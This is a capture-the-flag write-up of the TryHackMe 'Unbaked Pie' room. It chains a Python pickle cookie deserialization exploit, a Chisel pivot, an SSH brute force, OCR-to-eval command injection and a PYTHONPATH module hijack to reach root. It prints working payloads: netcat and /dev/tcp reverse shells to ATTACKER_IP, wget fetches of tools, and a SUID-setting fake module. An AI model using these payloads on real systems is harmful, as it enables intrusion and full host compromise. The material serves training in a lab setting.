# TryHackMe - Unbaked Pie

* **Platform:** TryHackMe
* **Room:** Unbaked Pie
* **Difficulty:** Medium
* **Tools Used:** Nmap, Burp Suite, Python, pickle, netcat, Chisel, Hydra, SSH, sqlite3, pytesseract


## TL;DR Summary

```txt
       Port Enumeration
              ↓
       Django Debug Enumeration
              ↓
       Pickle Cookie Analysis
              ↓
       Insecure Deserialization
              ↓
       Docker Container Shell
              ↓
       Chisel SSH Pivot
              ↓
          Ramsey Access
              ↓
       OCR eval Command Injection
              ↓
          Oliver Access
              ↓
       Python Library Hijacking
              ↓
             Root
```

## Enumeration

Set the target IP:

```bash
export ip=10.10.10.10
```

Run a full Nmap scan:

```bash
nmap -Pn -sC -sV -p- $ip
5003/tcp  open  http
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.1 200 OK
|     Server: WSGIServer/0.2 CPython/3.8.6
```

Only port `5003` is open and it is running a Python web application.

Open the website and enumerate the available pages:

```bash
ffuf -u http://$ip:5003/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302
admin/
about/
search/
accounts/
static/
media/
```

The application is running Django with debug mode enabled. The error page discloses Django and Python version information.

The search function creates a cookie named `search_cookie`.

Capture a search request with Burp Suite and decode the cookie:

```bash
echo 'gASVCAAAAAAAAACMBHRlc3SULg==' | base64 -d | xxd
00000000: 8004 9508 0000 0000 0000 008c 0474 6573
00000010: 7494 2e
```

The decoded value is a Python pickle object containing the search query.

## Analysis

The application accepts user input, serializes it with Python pickle, encodes it with Base64, and later deserializes the cookie.

Python pickle is unsafe when an attacker can control the serialized object. A malicious object can execute a system command during deserialization.

Create a pickle payload that opens a reverse shell:

```bash
cat > exploit.py <<'PY'
import base64
import os
import pickle

class Exploit:
    def __reduce__(self):
        command = "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f"
        return os.system, (command,)

print(base64.b64encode(pickle.dumps(Exploit())).decode())
PY
python3 exploit.py
********************************
```

The output is a Base64-encoded malicious pickle object.

## Exploitation

Start a listener on the attacker machine:

```bash
nc -lvnp 4444
listening on [any] 4444 ...
```

Replace the `search_cookie` value in Burp Suite with the generated payload and send another search request.

```bash
Cookie: search_cookie=********************************
HTTP/1.1 200 OK
```

The server deserializes the malicious object and executes the command:

```bash
connect to [ATTACKER_IP] from (UNKNOWN) [10.10.10.10] 45678
root@container:/home#
```

Check the current user and container network:

```bash
whoami; hostname; id; ip addr
root
********************************
uid=0(root) gid=0(root) groups=0(root)
inet 172.17.0.2/16
```

The shell is running as root inside a Docker container.

Check for the Docker environment:

```bash
ls -la /
-rwxr-xr-x 1 root root 0 .dockerenv
drwxr-xr-x 1 root root 4.0K home
drwxr-xr-x 1 root root 4.0K root
```

Read the container root history:

```bash
cat /root/.bash_history | sort -u
ssh 172.17.0.1
ssh 172.17.0.2
ssh ramsey@172.17.0.1
```

The history reveals the host address and a valid username.

Scan the Docker host:

```bash
nc -zv 172.17.0.1 1-65535
172.17.0.1 22 (ssh) open
172.17.0.1 5003 (?) open
```

Forward the host SSH service through Chisel.

Start the Chisel server on the attacker machine:

```bash
./chisel server --reverse -p 8888
server: Reverse tunnelling enabled
server: Listening on http://0.0.0.0:8888
```

Download and run the Chisel client in the container:

```bash
wget http://ATTACKER_IP/chisel -O /tmp/chisel
chmod +x /tmp/chisel
/tmp/chisel client ATTACKER_IP:8888 R:2222:172.17.0.1:22
client: Connecting to ws://ATTACKER_IP:8888
client: Connected
```

Brute-force the forwarded SSH service:

```bash
hydra -l ramsey -P /usr/share/wordlists/rockyou.txt ssh://127.0.0.1 -s 2222
[2222][ssh] host: 127.0.0.1   login: ramsey   password: ********************************
```

Connect to the host as `ramsey`:

```bash
ssh ramsey@127.0.0.1 -p 2222
ramsey@127.0.0.1's password: ********************************
ramsey@unbaked:~$
```

Read the user flag:

```bash
cat /home/ramsey/user.txt
********************************
```

## Privilege Escalation

Check the commands `ramsey` can run with sudo:

```bash
sudo -l
User ramsey may run the following commands on unbaked:
    (oliver) /usr/bin/python /home/ramsey/vuln.py
```

Inspect the Python program:

```bash
cat /home/ramsey/vuln.py
import pytesseract
import os
...
LISTED = pytesseract.image_to_string(Image.open('payload.png'))
TOTAL = eval(LISTED)
```

The program extracts text from `payload.png` and executes it with Python `eval()`. The command runs as `oliver` through the sudo rule.

Create a real PNG containing the following text. A plain text file renamed to `.png` will fail with `Image.open()`.

```bash
__import__('os').system('bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"')
```

```bash
python3 - <<'PY'
from PIL import Image, ImageDraw

payload = "__import__('os').system('bash -c \"bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\"')"
image = Image.new('RGB', (2200, 180), 'white')
ImageDraw.Draw(image).text((20, 60), payload, fill='black')
image.save('payload.png')
PY
```

Transfer the malicious image to the target:

```bash
python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80
```

```bash
wget http://ATTACKER_IP/payload.png -O /home/ramsey/payload.png
Saving to: 'payload.png'
```

Start a listener and execute the vulnerable program:

```bash
nc -lvnp 4444
cd /home/ramsey
sudo -u oliver /usr/bin/python /home/ramsey/vuln.py
--------- WELCOME! ---------
Enter Options >> 2
Waiting to extract...
oliver@unbaked:~$
```

Check the current user:

```bash
whoami; id
oliver
uid=1002(oliver) gid=1002(oliver) groups=1002(oliver),1003(sysadmin)
```

Check Oliver's sudo permissions:

```bash
sudo -l
User oliver may run the following commands on unbaked:
    (root) SETENV: NOPASSWD: /usr/bin/python /opt/dockerScript.py
```

Inspect the root-executed Python script:

```bash
cat /opt/dockerScript.py
import docker
client = docker.from_env()
client.containers.run("python-django:latest", "sleep infinity", detach=True)
```

The script imports the Python `docker` module from the current Python path. I created a malicious module with the same name.

Create a fake `docker.py` module:

```bash
mkdir -p /dev/shm/payload
cd /dev/shm/payload
printf 'import os\nos.system("chmod +s /bin/bash")\n' > docker.py
cat docker.py
import os
os.system("chmod +s /bin/bash")
```

Run the script with a controlled `PYTHONPATH`:

```bash
sudo PYTHONPATH=/dev/shm/payload /usr/bin/python /opt/dockerScript.py
Traceback: AttributeError: 'module' object has no attribute 'from_env'
```

The error is expected because the malicious module does not contain `from_env`, but the module was imported as root and the command executed.

Check the SUID bit on `/bin/bash`:

```bash
ls -lah /bin/bash
-rwsr-sr-x 1 root root 1014K /bin/bash
```

Spawn a privileged Bash shell:

```bash
/bin/bash -p
bash-4.3# whoami
root
```

Read the root flag:

```bash
cat /root/root.txt
flag: ********************************
```

## What We Learned

* **Insecure Deserialization:** User-controlled Python pickle objects can execute commands during deserialization.
* **Container Enumeration:** A root shell inside Docker is not the same as root access on the host.
* **Pivoting:** Chisel can forward an internal SSH service to the attacker machine.
* **Unsafe eval:** OCR output passed directly to `eval()` can become command execution.
* **Python Path Hijacking:** A writable module loaded through `PYTHONPATH` can execute code with higher privileges.
